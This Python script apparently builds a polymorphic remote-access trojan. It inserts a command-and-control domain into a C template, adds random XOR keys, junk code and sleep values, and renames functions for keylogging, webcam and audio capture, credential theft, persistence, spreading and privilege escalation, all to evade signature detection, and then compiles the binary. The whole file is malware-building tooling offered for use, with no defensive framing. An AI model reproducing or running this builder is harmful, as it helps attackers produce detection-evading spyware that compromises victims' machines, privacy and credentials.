#!/usr/bin/env python3
import random
import string
import os
import subprocess
import sys
import json
import time
import argparse

parser = argparse.ArgumentParser()
parser.add_argument('--domain', default='your-domain.com', help='C2 domain')
parser.add_argument('--output', default='rat_beast', help='Output filename')
args = parser.parse_args()

C2_DOMAIN = args.domain
OUTPUT_NAME = args.output

XOR_KEYS = ["".join(random.choices(string.ascii_letters + string.digits, k=16)) for _ in range(10)]
JUNK_VARS = ["".join(random.choices(string.ascii_lowercase, k=8)) for _ in range(30)]

def generate_junk_code():
    junk = []
    used_vars = set()
    for _ in range(random.randint(5, 15)):
        var = random.choice(JUNK_VARS)
        while var in used_vars:
            var = random.choice(JUNK_VARS)
        used_vars.add(var)
        val = random.randint(1, 9999)
        junk.append(f"int {var} = {val};")
        if random.random() > 0.5:
            junk.append(f"printf(\"%d\\n\", {var});")
        if random.random() > 0.7:
            junk.append(f"{var} = {var} * {random.randint(2,5)} + {random.randint(1,10)};")
        if random.random() > 0.8:
            junk.append(f"char {generate_random_string(6)}[] = \"{generate_random_string(15)}\";")
    return "\n    ".join(junk)

def generate_random_sleep():
    return random.randint(1, 60)

def generate_random_key():
    return random.choice(XOR_KEYS)

def generate_random_string(length=10):
    return "".join(random.choices(string.ascii_letters, k=length))

def generate_function_names():
    funcs = []
    for _ in range(25):
        funcs.append("".join(random.choices(string.ascii_lowercase, k=random.randint(6,12))))
    return funcs

print("[+] Generating Polymorphic Beast RAT...")
print(f"[+] C2 Domain: {C2_DOMAIN}")
print(f"[+] Output: {OUTPUT_NAME}")

func_names = generate_function_names()

with open('rat_template.c', 'r') as f:
    template = f.read()

code = template.replace('{{C2_DOMAIN}}', C2_DOMAIN)
code = code.replace('{{XOR_KEY}}', generate_random_key())
code = code.replace('{{JUNK_CODE}}', generate_junk_code())
code = code.replace('{{RANDOM_SLEEP}}', str(generate_random_sleep()))

for i, name in enumerate(['crypto_func', 'net_func', 'persist_func', 'debug_func', 'cmd_func', 
                          'keylog_func', 'screen_func', 'audio_func', 'creds_func',
                          'download_func', 'spread_func', 'elevate_func', 'webcam_func', 
                          'history_func', 'ssh_func']):
    code = code.replace(name, func_names[i] if i < len(func_names) else name + "_" + generate_random_string(4))

var_name = generate_random_string(6)
junk_footer = f"""
// Random junk at the end
void {generate_random_string(8)}_junk() {{
    int {var_name} = {random.randint(100,999)};
    char {generate_random_string(8)}[] = "{generate_random_string(20)}";
    {var_name} = {random.randint(1,10)};
    for(int i=0; i<{random.randint(1,5)}; i++) {{ {var_name}++; }}
}}
"""
code += junk_footer

with open('rat_polymorphic.c', 'w') as f:
    f.write(code)

print("[+] Generated polymorphic RAT code")

if sys.platform == 'win32':
    os.system(f'x86_64-w64-mingw32-gcc -O2 rat_polymorphic.c -o {OUTPUT_NAME}.exe -lws2_32 -luser32 -lgdi32 -lwinmm -lole32 -lcrypt32 -liphlpapi -lpthread -lsqlite3 -mwindows -s')
    print(f"[+] Compiled {OUTPUT_NAME}.exe")
else:
    os.system(f'gcc -O2 rat_polymorphic.c -o {OUTPUT_NAME} -lpthread -s')
    print(f"[+] Compiled {OUTPUT_NAME}")

print("[+] Done!")
